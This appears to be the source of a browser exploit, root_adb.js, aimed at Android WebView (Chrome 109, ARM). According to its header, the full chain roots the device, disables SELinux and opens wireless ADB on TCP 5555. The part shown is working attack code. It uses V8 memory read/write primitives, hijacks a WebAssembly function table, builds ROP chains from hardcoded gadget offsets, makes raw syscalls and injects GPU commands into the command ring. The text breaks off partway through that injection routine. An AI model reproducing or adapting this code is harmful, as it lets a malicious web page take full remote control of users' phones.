/*
 * root_adb.js -- clean one-shot temporary root + wireless ADB.
 *
 * Runs the same device-verified chain as the POC (renderer exec -> Qmaster
 * vtable tail-call -> Qmaster system()), then writes the self-contained
 * RootAdb DEX and host ADB public key into Qmaster's app data directory,
 * launches RootAdb as uid 10055, and leaves it running. RootAdb patches its
 * own credentials, clears SELinux enforcing, starts adbd on TCP/5555, and
 * holds the probe alive so adbd stays up.
 *
 * External dependencies: only the harness page itself. The compressed DEX
 * and ADB public key are embedded in /root_adb_payload.js; no helper TCP server
 * is required.
 */
(function () {
  "use strict";

  var report = (window.PSP && window.PSP.report) ? window.PSP.report : function () {};
  function sync(k, v) {
    try {
      if (window.PSP && window.PSP.markSync) {
        window.PSP.markSync("raw." + k, String(v).slice(0, 680));
      }
    } catch (e) {}
  }
  function hx(x) {
    try { return "0x" + BigInt.asUintN(32, BigInt(x)).toString(16); }
    catch (e) { return String(x); }
  }
  function hx8(x) {
    var s = "00000000" + (x >>> 0).toString(16);
    return s.slice(-8);
  }
  function toHexBytes(arr, start, len) {
    var s = "";
    for (var i = 0; i < len; i++) {
      var b = arr[start + i] & 255;
      s += (b < 16 ? "0" : "") + b.toString(16);
    }
    return s;
  }

  var ROOT_DEX_SIZE = 49460; /* RootAdb classes.dex uncompressed */

  /* Same 117-byte wat module as tier1_cx; see tools/build_cx_module.py. */
  var MODULE = new Uint8Array([
    0, 97, 115, 109, 1, 0, 0, 0, 1, 10, 2, 96, 2, 127, 127, 1, 127, 96, 0,
    0, 2, 8, 1, 1, 101, 2, 99, 98, 0, 1, 3, 3, 2, 0, 0, 4, 4, 1, 112, 0, 2,
    5, 3, 1, 0, 1, 7, 19, 3, 3, 109, 101, 109, 2, 0, 3, 116, 98, 108, 1, 0,
    3, 114, 117, 110, 0, 2, 9, 8, 1, 0, 65, 0, 11, 2, 1, 1, 10, 38, 2, 4, 0,
    65, 0, 11, 31, 0, 32, 0, 32, 1, 65, 0, 17, 0, 0, 69, 4, 64, 16, 0, 32, 0,
    65, 1, 65, 1, 17, 0, 0, 26, 11, 65, 193, 130, 1, 11
  ]);

  var ENV_OFF = 0x100;
  var ENV2_OFF = 0x300;
  var ROP_OFF = 0x2000;
  var MARK_OFF = 0x6000;
  var MAPS_PATH_OFF = 0x7000;
  var READBUF_OFF = 0x8000;
  var STAGE_OFF = 0xa000;            /* ROP memcpy staging buffer, 16 KiB */

  /* Offsets in the armeabi-v7a libwebviewchromium.so. */
  var OFF_GADGET = 0x12b5d24n;       /* ARM pop {r0,r1,r2,pc} */
  var OFF_POP_R3_GADGET = 0x1e02798n;/* ARM ldm sp!,{r0,r1,r2,r3,ip,lr,pc} */
  var OFF_STORE_GADGET = 0xfd4916n;  /* Thumb str r0,[r3,#8]; add sp,#0x2c; pop.w */
  var OFF_SETJMP_PLT = 0x3cc2050n;
  var OFF_LONGJMP_PLT = 0x3cc2060n;
  var OFF_SYSCALL_PLT = 0x3cc1660n;
  var OFF_MEMCPY_PLT = 0x3cc2e40n;

  /* Raw GLES2 command ids (Chrome 109 / branch 5414). */
  var CMD_NOOP = 0;
  var CMD_SET_BUCKET_SIZE = 2;
  var CMD_SET_BUCKET_DATA_IMM = 4;
  var CMD_GET_BUCKET_START = 5;
  var CMD_CLEAR_COLOR = 280;
  var CMD_CREATE_SHADER = 299;
  var CMD_GET_SHADER_SOURCE = 362;
  var CMD_SHADER_SOURCE_BUCKET = 409;
  var SHADER_ID = 0x5151;
  var GL_VERTEX_SHADER = 0x8b31;

  function cmdHeader(cmd, size) {
    return (((cmd & 0x7ff) << 21) | (size & 0x1fffff)) >>> 0;
  }

  function run() {
    sync("begin", "ROOT-ADB");

    var payload = window.ROOT_ADB_PAYLOAD || null;
    var rootB64 = payload && payload.dexGzipB64 ? String(payload.dexGzipB64) : "";
    var rootKey = payload && payload.adbPubKey ? String(payload.adbPubKey) : "";
    if (!rootB64 || !rootKey) {
      sync("verdict", "PAYLOAD_MISSING");
      return;
    }

    var cbCalls = 0;
    var patched = false;
    var st = { chk: false, cb: function () {} };

    /* Build wasm module before installing primitives. */
    var mod, inst, mem, mem8, mem32;
    try {
      mod = new WebAssembly.Module(MODULE);
      inst = new WebAssembly.Instance(mod, { e: { cb: function () {
        cbCalls++;
        if (st.cb) st.cb();
      } } });
      mem = inst.exports.mem;
      mem8 = new Uint8Array(mem.buffer);
      mem32 = new Uint32Array(mem.buffer);
    } catch (e) {
      sync("verdict", "MODULE_FAIL " + (e && e.message || e));
      return;
    }
    var tbl = inst.exports.tbl;

    var V = window.__pspV8;
    if (!V) { sync("verdict", "NO_PRIMS"); return; }
    if (!V.ready) {
      sync("prim", "installing");
      V.install();
      sync("prim", V.ready ? "ready" : "not-ready");
    } else {
      sync("prim", "already-ready");
    }
    if (!V.ready) { sync("verdict", "NO_PRIMS"); return; }

    /* Raw 32-bit read returning BigInt (tier1_cx convention) and Number. */
    function r32b(a) { return V.read64(a & 0xffffffffn) & 0xffffffffn; }
    function r32(a) { return Number(r32b(BigInt(a) & 0xffffffffn)) >>> 0; }
    function r32n(a) { return Number(r32b(a)) >>> 0; }
    /* Field at byte offset off of a BigInt tagged object/pointer. */
    function fld(tagged, off) {
      return r32b((tagged + BigInt(off)) & 0xffffffffn);
    }
    function w64(a, v) {
      V.write64(BigInt(a) & 0xffffffffn, BigInt.asUintN(64, v));
    }

    /* --- locate libwebview base (same chain as tier1_cx) --- */
    var ta = V.addr_of(tbl);
    var instp = fld(ta, 0x0c);
    if ((instp & 1n) === 0n) { sync("verdict", "INST_BAD"); return; }
    var mw = V.read64((instp + 0x20n) & 0xffffffffn);
    var memBase = mw & 0xffffffffn;
    var memSize = (mw >> 32n) & 0xffffffffn;
    sync("mem", "base=" + hx(memBase) + " size=" + hx(memSize));
    if (memBase === 0n || memSize !== 0x10000n || (memBase & 3n) !== 0n) {
      sync("verdict", "MEM_LAYOUT_BAD"); return;
    }
    var ifts = fld(instp, 0x8c);
    if ((ifts & 1n) === 0n) { sync("verdict", "IFTS_BAD"); return; }
    var ift = r32b((ifts + 8n) & 0xffffffffn);
    if ((ift & 1n) === 0n) { sync("verdict", "IFT_BAD"); return; }
    var iftSize = fld(ift, 4);
    var sigPtr = fld(ift, 8);
    var tgtPtr = fld(ift, 0x0c);
    var refsArr = fld(ift, 0x14);
    if (iftSize !== 2n || sigPtr === 0n || tgtPtr === 0n || (refsArr & 1n) === 0n) {
      sync("verdict", "IFT_LAYOUT_BAD"); return;
    }
    var instTgt = fld(instp, 0x30);
    var instSig = fld(instp, 0x34);
    if (instTgt !== tgtPtr || instSig !== sigPtr) {
      sync("verdict", "INSTANCE_SHORTCUT_BAD"); return;
    }

    var modAddr = V.addr_of(mod);
    var mgd = fld(modAddr, 0x0c);
    var faddr = fld(mgd, 4);
    if ((faddr & 3n) !== 0n) { sync("verdict", "MPD_BAD"); return; }
    var destr = r32b((faddr + 0x10n) & 0xffffffffn);
    if (destr === 0n) { sync("verdict", "DESTR_BAD"); return; }
    var p = (destr & ~1n) & ~0xfffn;
    var base = 0n;
    for (var n = 0; n < 0x4000; n++) {
      if (r32b(p) === 0x464c457fn) { base = p; break; }
      if (p < 0x1000n) break;
      p -= 0x1000n;
    }
    if (base === 0n) { sync("verdict", "NO_ELF_BASE"); return; }
    var baseNum = Number(base & 0xffffffffn) >>> 0;
    sync("base", "base=" + hx(base));
    if (r32(baseNum + 0x10) !== 0x00280003) {
      sync("verdict", "ELF_HDR_BAD"); return;
    }

    var gadget = (base + OFF_GADGET) & 0xffffffffn;
    var gadget3 = (base + OFF_POP_R3_GADGET) & 0xffffffffn;
    var storeG = (base + OFF_STORE_GADGET) & 0xffffffffn;
    var storeThumb = (storeG | 1n) & 0xffffffffn;
    var pltS = (base + OFF_SETJMP_PLT) & 0xffffffffn;
    var pltL = (base + OFF_LONGJMP_PLT) & 0xffffffffn;
    var pltY = (base + OFF_SYSCALL_PLT) & 0xffffffffn;
    var pltC = (base + OFF_MEMCPY_PLT) & 0xffffffffn;
    var wg = r32(Number(gadget));
    var wg3 = r32(Number(gadget3));
    var wsg0 = r32(Number(storeG - 2n));
    var wsg1 = r32(Number(storeG + 2n));
    var wmc0 = r32(Number(pltC));
    var wmc3 = r32(Number(pltC + 8n));
    if (wg !== 0xe8bd8007 || wg3 !== 0xe8bdd00f ||
        wsg0 !== 0x6098980a || wsg1 !== 0xe8bdb00b ||
        wmc0 !== 0xe28fc602 || wmc3 !== 0xe5bcff08) {
      sync("verdict", "OFFSET_VERIFY_FAIL " + hx(wg) + "/" + hx(wg3) +
           "/" + hx(wsg0) + "/" + hx(wsg1) + "/" + hx(wmc0) + "/" + hx(wmc3));
      return;
    }

    var envAddr = (memBase + BigInt(ENV_OFF)) & 0xffffffffn;
    var env2Addr = (memBase + BigInt(ENV2_OFF)) & 0xffffffffn;
    var ropAddr = (memBase + BigInt(ROP_OFF)) & 0xffffffffn;
    var markAddr = (memBase + BigInt(MARK_OFF)) & 0xffffffffn;
    var mapsPathAddr = (memBase + BigInt(MAPS_PATH_OFF)) & 0xffffffffn;
    var readbufAddr = (memBase + BigInt(READBUF_OFF)) & 0xffffffffn;
    var ei = ENV_OFF / 4;
    var ej = ENV2_OFF / 4;

    function readJmpBuf(tag) {
      var w0 = mem32[ei] >>> 0;
      var cookie = (w0 & 0xfffffffe) >>> 0;
      var chk = 0;
      for (var i = 0; i <= 28; i++) chk = (chk ^ (mem32[ei + i] >>> 0)) >>> 0;
      var stored = mem32[ei + 31] >>> 0;
      st.cookie = cookie;
      st.chk = (chk === stored);
    }
    function copyJmpBuf() {
      for (var k = 0; k < 32; k++) mem32[ej + k] = mem32[ei + k];
    }
    function patchJmpToRop() {
      mem32[ei + 29] = ((Number(gadget) ^ st.cookie) >>> 0);
      mem32[ei + 30] = ((Number(ropAddr) ^ st.cookie) >>> 0);
    }
    function layCaptureTail(ri) {
      for (var k = 0; k < 8; k++) mem32[ri + 22 + k] = mem32[ei + 21 + k];
      mem32[ri + 30] = Number(gadget);
      mem32[ri + 31] = Number(env2Addr);
      mem32[ri + 32] = 1;
      mem32[ri + 33] = 0;
      mem32[ri + 34] = Number(pltL);
    }

    /* Overwrite IFT targets with setjmp@plt / longjmp@plt. */
    w64(tgtPtr, pltS | (pltL << 32n));

    /* Stage A: verify setjmp/longjmp works (also fixes st.cookie). */
    st.chk = false;
    st.cb = function () { readJmpBuf("A"); };
    cbCalls = 0;
    var resA = -999;
    try { resA = inst.exports.run(Number(envAddr), 0); } catch (e) {}
    sync("stageA", "res=" + resA + " cb=" + cbCalls + " chk=" + st.chk);
    if (resA !== 0x4141 || cbCalls !== 1 || !st.chk) {
      sync("verdict", "STAGE_A_FAIL res=" + resA + " chk=" + st.chk); return;
    }

    /* Raw syscall via libc syscall@plt; captures r0 with storeThumb. */
    function rawSys(nr, a1, a2, a3, tag) {
      mem32[MARK_OFF / 4] = 0xdeadbeef;
      st.chk = false;
      cbCalls = 0;
      patched = false;
      st.cb = function () {
        readJmpBuf("S_" + tag);
        if (!st.chk) return;
        copyJmpBuf();
        var ri = ROP_OFF / 4;
        mem32[ri + 0] = 0; mem32[ri + 1] = 0; mem32[ri + 2] = 0;
        mem32[ri + 3] = Number(gadget3);
        mem32[ri + 4] = nr >>> 0;
        mem32[ri + 5] = a1 >>> 0;
        mem32[ri + 6] = a2 >>> 0;
        mem32[ri + 7] = a3 >>> 0;
        mem32[ri + 8] = 0;
        mem32[ri + 9] = Number(storeThumb);
        mem32[ri + 10] = Number(pltY);
        mem32[ri + 11] = Number(markAddr - 8n);
        mem32[ri + 12] = 0; mem32[ri + 13] = 0; mem32[ri + 14] = 0;
        layCaptureTail(ri);
        patchJmpToRop();
        patched = true;
      };
      var r = -999, thr = "";
      try { r = inst.exports.run(Number(envAddr), 0); }
      catch (e) { thr = String(e && (e.message || e.name) || e); }
      var ret = mem32[MARK_OFF / 4] >>> 0;
      if (r !== 0x4141 || cbCalls !== 1 || !patched || !st.chk) {
        sync("sysErr", tag + " r=" + r + " thr=" + thr + " chk=" + st.chk);
        return -999;
      }
      return ret;
    }

    /* ROP call to libwebview memcpy@plt.  This does not use V8 AAR/AAW, so it
       keeps working after the GC-heavy FBO pool setup. */
    function rawMemcpyCall(dst, src, len) {
      st.chk = false;
      cbCalls = 0;
      patched = false;
      st.cb = function () {
        readJmpBuf("MC");
        if (!st.chk) return;
        copyJmpBuf();
        var ri = ROP_OFF / 4;
        mem32[ri + 0] = dst >>> 0;
        mem32[ri + 1] = src >>> 0;
        mem32[ri + 2] = len >>> 0;
        mem32[ri + 3] = Number(pltC);
        mem32[ri + 4] = Number(env2Addr);
        mem32[ri + 5] = 1;
        mem32[ri + 6] = 0;
        mem32[ri + 7] = Number(pltL);
        patchJmpToRop();
        patched = true;
      };
      var r = -999, thr = "";
      try { r = inst.exports.run(Number(envAddr), 0); }
      catch (e) { thr = String(e && (e.message || e.name) || e); }
      return (r === 0x4141 && cbCalls === 1 && patched && st.chk);
    }
    function rawReadBytes(addr, len) {
      if (len <= 0) return [];
      if (len > 0x4000) len = 0x4000;
      var ok = rawMemcpyCall(Number(memBase) + STAGE_OFF, addr >>> 0, len);
      if (!ok) return null;
      var out = [];
      for (var i = 0; i < len; i++) out.push(mem8[STAGE_OFF + i]);
      return out;
    }
    function rawWriteBytes(addr, bytes) {
      var len = bytes.length;
      if (len <= 0) return true;
      if (len > 0x4000) return false;
      for (var i = 0; i < len; i++) mem8[STAGE_OFF + i] = bytes[i] & 255;
      return rawMemcpyCall(addr >>> 0, Number(memBase) + STAGE_OFF, len);
    }

    /* --- create the WebGL2 context whose command ring we will inspect --- */
    var canvas = document.createElement("canvas");
    canvas.width = 64; canvas.height = 64;
    canvas.style.cssText = "position:fixed;left:-2000px;top:0";
    document.body.appendChild(canvas);
    var gl = null;
    try {
      gl = canvas.getContext("webgl2", {
        alpha: true, antialias: false, depth: false, stencil: false,
        preserveDrawingBuffer: false, powerPreference: "high-performance"
      });
    } catch (e) {}
    if (!gl) { sync("verdict", "NO_WEBGL2"); return; }
    var dbg = gl.getExtension("WEBGL_debug_renderer_info");
    sync("gl", "rend=" + (dbg ? gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL) : gl.getParameter(gl.RENDERER)) +
         " maxTex=" + gl.getParameter(gl.MAX_TEXTURE_SIZE));
    gl.getError();  /* force context init to complete before maps */

    /* --- read /proc/self/maps completely via raw open/read --- */
    var path = "/proc/self/maps";
    for (var pi = 0; pi < path.length; pi++) mem8[MAPS_PATH_OFF + pi] = path.charCodeAt(pi);
    mem8[MAPS_PATH_OFF + path.length] = 0;
    var fdMaps = rawSys(5, Number(mapsPathAddr), 0, 0, "OPEN");
    sync("mapsOpen", "fd=" + hx(fdMaps));
    if (fdMaps === 0xffffffff || fdMaps > 0x1000) {
      sync("verdict", "MAPS_OPEN_FAIL fd=" + hx(fdMaps)); return;
    }
    var mapsText = "";
    var mapsBytes = 0;
    var chunkIdx = 0;
    for (var rd = 0; rd < 32; rd++) {
      var nrd = rawSys(3, fdMaps, Number(readbufAddr), 0x1000, "RD" + rd);
      if (nrd === 0 || nrd > 0x1000) break;
      var cs = "";
      for (var bi = 0; bi < nrd; bi++) cs += String.fromCharCode(mem8[READBUF_OFF + bi]);
      mapsText += cs;
      mapsBytes += nrd;
      chunkIdx++;
    }
    sync("mapsRead", "bytes=" + mapsBytes + " chunks=" + chunkIdx);

    /* Parse maps. */
    var MAPS = [];
    var mlines = mapsText.split("\n");
    var reMap = /^([0-9a-f]+)-([0-9a-f]+)\s+(\S+)\s+([0-9a-f]+)\s+(\S+)\s+(\d+)\s*(.*)$/;
    for (var li = 0; li < mlines.length; li++) {
      var mm = reMap.exec(mlines[li]);
      if (!mm) continue;
      var ms = parseInt(mm[1], 16);
      var me = parseInt(mm[2], 16);
      MAPS.push({
        start: ms, end: me, size: me - ms, perms: mm[3],
        name: mm[7] || ""
      });
    }
    sync("mapsParsed", "n=" + MAPS.length + " hb=" + MAPS.filter(function (m) { return m.perms === "rw-s"; }).length);
    if (!MAPS.length) { sync("verdict", "MAPS_PARSE_FAIL"); return; }

    /* --- find the command ring mapping using ClearColor marker commands --- */
    var fbuf2 = new ArrayBuffer(4);
    var f32b = new Float32Array(fbuf2);
    var u32b = new Uint32Array(fbuf2);
    function fbits(bits) { u32b[0] = bits >>> 0; return f32b[0]; }
    var markSeq = 0;
    function markBit(seq) {
      /* 0x3e000000..0x3e0fffff: positive finite floats around 0.125-0.141 */
      return (0x3e000000 + ((seq * 0x1357) & 0xfffff)) >>> 0;
    }
    function issueMarkers(calls) {
      for (var i = 0; i < calls; i++) {
        var b0 = markBit(markSeq), b1 = markBit(markSeq + 1),
            b2 = markBit(markSeq + 2), b3 = markBit(markSeq + 3);
        markSeq += 4;
        gl.clearColor(fbits(b0), fbits(b1), fbits(b2), fbits(b3));
      }
    }
    function readWord(a) {
      a = a >>> 0;
      var al = a - (a % 8);
      var q = V.read64(BigInt(al));
      var half = (a % 8 === 4) ? 32 : 0;
      return Number((q >> BigInt(half)) & 0xffffffffn) >>> 0;
    }
    function verifyMarkSeq(addr, S0, calls) {
      for (var i = 0; i < calls; i++) {
        var a = addr + i * 20;
        if (readWord(a) !== 0x23000005) return false;
        if (readWord(a + 4) !== markBit(S0 + i * 4)) return false;
        if (i === 0) {
          if (readWord(a + 8) !== markBit(S0 + 1) ||
              readWord(a + 12) !== markBit(S0 + 2) ||
              readWord(a + 16) !== markBit(S0 + 3)) return false;
        }
      }
      return true;
    }
    function rd32(bytes, off) {
      return ((bytes[off] | (bytes[off + 1] << 8) |
               (bytes[off + 2] << 16) | (bytes[off + 3] << 24)) >>> 0);
    }
    function verifyMarkBytes(bytes, S0, calls) {
      if (!bytes || bytes.length < calls * 20) return false;
      for (var i = 0; i < calls; i++) {
        var a = i * 20;
        if (rd32(bytes, a) !== 0x23000005) return false;
        if (rd32(bytes, a + 4) !== markBit(S0 + i * 4)) return false;
        if (i === 0) {
          if (rd32(bytes, a + 8) !== markBit(S0 + 1) ||
              rd32(bytes, a + 12) !== markBit(S0 + 2) ||
              rd32(bytes, a + 16) !== markBit(S0 + 3)) return false;
        }
      }
      return true;
    }
    function alignUp8(x) { var r = x % 8; return r === 0 ? x : x + (8 - r); }
    function scanMapForSeq(m, S0, calls) {
      var end = m.end - 8;
      var a = alignUp8(m.start);
      for (; a <= end; a += 8) {
        var q = V.read64(BigInt(a));
        var lo = Number(q & 0xffffffffn) >>> 0;
        var hi = Number((q >> 32n) & 0xffffffffn) >>> 0;
        if (lo === 0x23000005 && hi === markBit(S0)) {
          if (verifyMarkSeq(a, S0, calls)) return a;
        } else if (hi === 0x23000005 && (a + 12) <= m.end) {
          var q2 = V.read64(BigInt(a + 8));
          if ((Number(q2 & 0xffffffffn) >>> 0) === markBit(S0)) {
            if (verifyMarkSeq(a + 4, S0, calls)) return a + 4;
          }
        }
      }
      return 0;
    }

    var S0 = markSeq;
    var MARK_CALLS = 16;
    issueMarkers(MARK_CALLS);

    var rws = MAPS.filter(function (m) {
      return m.perms === "rw-s" && m.size >= 0x4000 && m.size <= 0x400000;
    });
    sync("rws", "n=" + rws.length + " " + rws.map(function (m) {
      return hx(m.start) + "+" + hx(m.size);
    }).join(" ").slice(0, 620));

    var ringBase = 0, ringSize = 0, ringOff = 0, ringMap = null;
    var tScan0 = Date.now();
    for (var ri = 0; ri < rws.length && !ringBase; ri++) {
      var found = scanMapForSeq(rws[ri], S0, MARK_CALLS);
      if (found) {
        ringBase = rws[ri].start;
        ringSize = rws[ri].size;
        ringOff = found - ringBase;
        ringMap = rws[ri];
      }
    }
    if (!ringBase) {
      /* Fallback: scan any rw mapping up to 4 MiB. */
      for (var mi = 0; mi < MAPS.length && !ringBase; mi++) {
        var m = MAPS[mi];
        if (m.perms.indexOf("rw") !== 0 || m.size < 0x4000 || m.size > 0x400000) continue;
        if (m.perms === "rw-s") continue;
        var f2 = scanMapForSeq(m, S0, MARK_CALLS);
        if (f2) {
          ringBase = m.start; ringSize = m.size; ringOff = f2 - ringBase; ringMap = m;
        }
      }
    }
    sync("ringScan", "ms=" + (Date.now() - tScan0) + " base=" + hx(ringBase) +
         " size=" + hx(ringSize) + " off=" + hx(ringOff) + " name=" +
         (ringMap ? ringMap.name : "").slice(0, 80));
    if (!ringBase) { sync("verdict", "NO_RING"); return; }
    gl.getError();  /* drain marker ClearColor block, ring is idle again */

    /* --- locate CommandBufferHelper & ring_buffer_id_ --- */
    function inLibRange(v) {
      return v >= baseNum && v < (baseNum + 0x5000000);
    }
    function validateHelper(A, m) {
      if (A < m.start || A + 80 > m.end) return null;
      var q0 = V.read64(BigInt(A));
      var vptr = Number(q0 & 0xffffffffn) >>> 0;
      if (!inLibRange(vptr)) return null;
      var q1 = V.read64(BigInt(A + 8));
      var rid = Number(q1 & 0xffffffffn) >>> 0;
      var rsz = Number((q1 >> 32n) & 0xffffffffn) >>> 0;
      var q2 = V.read64(BigInt(A + 16));
      var rb = Number(q2 & 0xffffffffn) >>> 0;
      var entries = Number((q2 >> 32n) & 0xffffffffn) >>> 0;
      var q3 = V.read64(BigInt(A + 24));
      var total = Number(q3 & 0xffffffffn) >>> 0;
      if (rsz !== ringSize || entries !== ringBase ||
          total !== ((ringSize >>> 2) >>> 0)) return null;
      if (rid === 0 || rid > 0x100000 || rb === 0) return null;
      var q4 = V.read64(BigInt(A + 32));
      var token = Number(q4 & 0xffffffffn) >>> 0;
      var put = Number((q4 >> 32n) & 0xffffffffn) >>> 0;
      var q5 = V.read64(BigInt(A + 40));
      var lastTok = Number(q5 & 0xffffffffn) >>> 0;
      var getc = Number((q5 >> 32n) & 0xffffffffn) >>> 0;
      if (put >= total || getc >= total) return null;
      var q6 = V.read64(BigInt(A));
      var cmd = Number((q6 >> 32n) & 0xffffffffn) >>> 0;
      return {
        A: A, vptr: vptr, vptrOff: (vptr - baseNum) >>> 0,
        cmd: cmd, rid: rid, rsz: rsz, rb: rb, total: total,
        token: token, put: put, lastTok: lastTok, getc: getc
      };
    }

    var rwMaps = MAPS.filter(function (m) {
      return m.perms.indexOf("rw") === 0 && m.size >= 0x1000 &&
             !(m.start === ringBase && m.size === ringSize);
    });
    var scored = rwMaps.map(function (m) {
      var nm = m.name;
      var score = 50;
      if (nm.indexOf("v8") >= 0) score = 99;
      else if (nm.indexOf(".so") >= 0) score = 90;
      else if (/partition|alloc|heap|malloc|ashmem|memfd/i.test(nm)) score = 0;
      else if (nm === "" || nm.indexOf("[anon:") === 0) score = 10;
      return { m: m, score: score };
    });
    scored.sort(function (a, b) {
      if (a.score !== b.score) return a.score - b.score;
      return a.m.size - b.m.size;
    });

    var tHS0 = Date.now();
    var helper = null;
    var scannedBytes = 0;
    var rawHits = 0;
    var hitInfo = [];
    var scanBudget = 160 * 1024 * 1024;
    for (var si = 0; si < scored.length && !helper; si++) {
      var sm = scored[si].m;
      if (scored[si].score >= 90) continue;
      if (scannedBytes + sm.size > scanBudget) continue;
      var endAddr = sm.end - 8;
      var aa = alignUp8(sm.start);
      for (; aa <= endAddr; aa += 8) {
        var qq = V.read64(BigInt(aa));
        var lo = Number(qq & 0xffffffffn) >>> 0;
        var hi = Number((qq >> 32n) & 0xffffffffn) >>> 0;
        if (hi === ringBase) {
          rawHits++;
          if (hitInfo.length < 12 && aa >= sm.start + 16) {
            hitInfo.push(hx(aa - 16) + ":" + hx(readWord(aa - 16)) + "/" + hx(readWord(aa - 12)));
          }
          var hv = validateHelper(aa - 16, sm);
          if (hv) { helper = hv; break; }
        }
        if (lo === ringBase) {
          rawHits++;
          if (hitInfo.length < 12) hitInfo.push("lo@" + hx(aa));
          /* an 8-aligned pointer hit implies A=lo-20 (4 mod 8), try anyway
             with 64-bit reads split across words */
          var Alo = aa - 20;
          if (Alo >= sm.start && Alo + 80 <= sm.end) {
            var vptrLo = readWord(Alo);
            if (inLibRange(vptrLo) && readWord(Alo + 12) === ringSize &&
                readWord(Alo + 20) === ringBase && readWord(Alo + 24) === (ringSize >>> 2)) {
              helper = {
                A: Alo, vptr: vptrLo, vptrOff: (vptrLo - baseNum) >>> 0,
                cmd: readWord(Alo + 4), rid: readWord(Alo + 8),
                rsz: ringSize, rb: readWord(Alo + 16),
                total: ringSize >>> 2, token: readWord(Alo + 32),
                put: readWord(Alo + 36), lastTok: readWord(Alo + 40),
                getc: readWord(Alo + 44)
              };
              break;
            }
          }
        }
      }
      scannedBytes += sm.size;
    }
    sync("helperScan", "ms=" + (Date.now() - tHS0) + " bytes=" + scannedBytes +
         " hits=" + rawHits + " found=" + !!helper +
         (helper ? " A=" + hx(helper.A) + " rid=" + helper.rid + " put=" + helper.put +
                   " get=" + helper.getc + " vptrOff=" + hx(helper.vptrOff) +
                   " cmd=" + hx(helper.cmd) + " rb=" + hx(helper.rb) :
                   " hitInfo=" + hitInfo.join(" ").slice(0, 300)));
    if (!helper) { sync("verdict", "NO_HELPER"); return; }

    var helperA = helper.A;
    var ringId = helper.rid;
    var totalEntries = ringSize >>> 2;
    sync("helper", "A=" + hx(helperA) + " rid=" + ringId + " total=" + totalEntries +
         " vptrOff=" + hx(helper.vptrOff) + " cmd=" + hx(helper.cmd) +
         " put=" + helper.put + " get=" + helper.getc);

    /* --- ring write helpers (all V8 writes 8-byte aligned) --- */
    function writeWordsAt(addr, words) {
      var len = words.length;
      var alignedStart = addr - (addr % 8);
      var firstIdx = (addr - alignedStart) / 4; /* 0 or 1 */
      var totalWords = firstIdx + len;
      var chunks = Math.ceil(totalWords / 2);
      for (var c = 0; c < chunks; c++) {
        var a = alignedStart + c * 8;
        var old = V.read64(BigInt(a));
        var lo = Number(old & 0xffffffffn) >>> 0;
        var hi = Number((old >> 32n) & 0xffffffffn) >>> 0;
        for (var k = 0; k < 2; k++) {
          var wi = c * 2 + k - firstIdx;
          if (wi >= 0 && wi < len) {
            if (k === 0) lo = words[wi] >>> 0; else hi = words[wi] >>> 0;
          }
        }
        w64(a, (BigInt(hi) << 32n) | BigInt(lo));
      }
    }
    function readRingBytes(off, len) {
      var out = [];
      for (var i = 0; i < len; i += 4) {
        var w = readWord(ringBase + off + i);
        out.push(w & 255, (w >>> 8) & 255, (w >>> 16) & 255, (w >>> 24) & 255);
      }
      return out.slice(0, len);
    }

    /* --- raw command block constructor --- */
    function RawCmdBuf() { this.w = []; }
    RawCmdBuf.prototype.u32 = function (v) { this.w.push(v >>> 0); };
    RawCmdBuf.prototype.createShader = function (type, clientId) {
      this.u32(cmdHeader(CMD_CREATE_SHADER, 3));
      this.u32(type); this.u32(clientId);
    };
    RawCmdBuf.prototype.setBucketSize = function (bucket, size) {
      this.u32(cmdHeader(CMD_SET_BUCKET_SIZE, 3));
      this.u32(bucket); this.u32(size);
    };
    RawCmdBuf.prototype.setBucketDataImmediate = function (bucket, offset, bytes) {
      var n = bytes.length;
      var dataWords = Math.ceil(n / 4);
      var total = 4 + dataWords;
      this.u32(cmdHeader(CMD_SET_BUCKET_DATA_IMM, total));
      this.u32(bucket); this.u32(offset); this.u32(n);
      for (var i = 0; i < dataWords; i++) {
        var v = 0;
        for (var k = 0; k < 4; k++) {
          var idx = i * 4 + k;
          if (idx < n) v |= (bytes[idx] & 255) << (8 * k);
        }
        this.u32(v);
      }
    };
    RawCmdBuf.prototype.shaderSourceBucket = function (shader, bucket) {
      this.u32(cmdHeader(CMD_SHADER_SOURCE_BUCKET, 3));
      this.u32(shader); this.u32(bucket);
    };
    RawCmdBuf.prototype.getShaderSource = function (shader, bucket) {
      this.u32(cmdHeader(CMD_GET_SHADER_SOURCE, 3));
      this.u32(shader); this.u32(bucket);
    };
    RawCmdBuf.prototype.getBucketStart = function (bucket, resShm, resOff,
                                                  dataSize, dataShm, dataOff) {
      this.u32(cmdHeader(CMD_GET_BUCKET_START, 7));
      this.u32(bucket); this.u32(resShm); this.u32(resOff);
      this.u32(dataSize); this.u32(dataShm); this.u32(dataOff);
    };
    RawCmdBuf.prototype.noop = function (count) {
      this.u32(cmdHeader(CMD_NOOP, count));
    };

    function padTo(buf, reserved) {
      if (buf.w.length > reserved) return false;
      var rem = reserved - buf.w.length;
      if (rem > 0) {
        /* One Noop header whose size field covers all rem entries; fill the
           skipped slots with zeros so the patched block is self-contained. */
        buf.noop(rem);
        for (var i = 1; i < rem; i++) buf.u32(0);
      }
      return buf.w.length === reserved;
    }

    /* Injects raw entries via a reserved ClearColor marker block.  All remote
       reads/writes here use the ROP memcpy helper, never V8 AAW, so the path is
       independent of V8 heap/GC state after the FBO pool. */
    function injectBlock(tag, minEntries, buildFn, quiet) {
      var log = quiet ? function () {} : sync;
      log("inj." + tag, "enter");
      var ge0 = gl.getError(); /* drain & synchronize */
      log("inj." + tag, "drain=" + ge0);
      var hb = rawReadBytes((helperA + 32) >>> 0, 16);
      if (!hb) {
        sync("injectErr", tag + " helper-read-fail");
        return null;
      }
      var putBefore = rd32(hb, 4);
      var getBefore = rd32(hb, 12);
      var calls = Math.max(1, Math.ceil(minEntries / 5));
      var reserved = calls * 5;
      var S = markSeq;
      issueMarkers(calls);
      var cmdAddr = (ringBase + putBefore * 4) >>> 0;
      var rangeOk = (cmdAddr >= ringBase &&
                     cmdAddr + reserved * 4 <= ringBase + ringSize);
      if (!rangeOk) {
        sync("injectErr", tag + " range put=" + putBefore + " get=" + getBefore);
        return null;
      }
      var markBytes = rawReadBytes(cmdAddr, reserved * 4);
      var ok = verifyMarkBytes(markBytes, S, calls);
      if (!ok) {
        sync("injectErr", tag + " marker-not-found put=" + putBefore +
             " get=" + getBefore + " calls=" + calls);
        return null;
      }
      var cmdOff = cmdAddr - ringBase;
      var resOff, dataOff, dataSize;
      if (cmdOff < (ringSize / 2)) {
        resOff = ringSize - 0x2000;
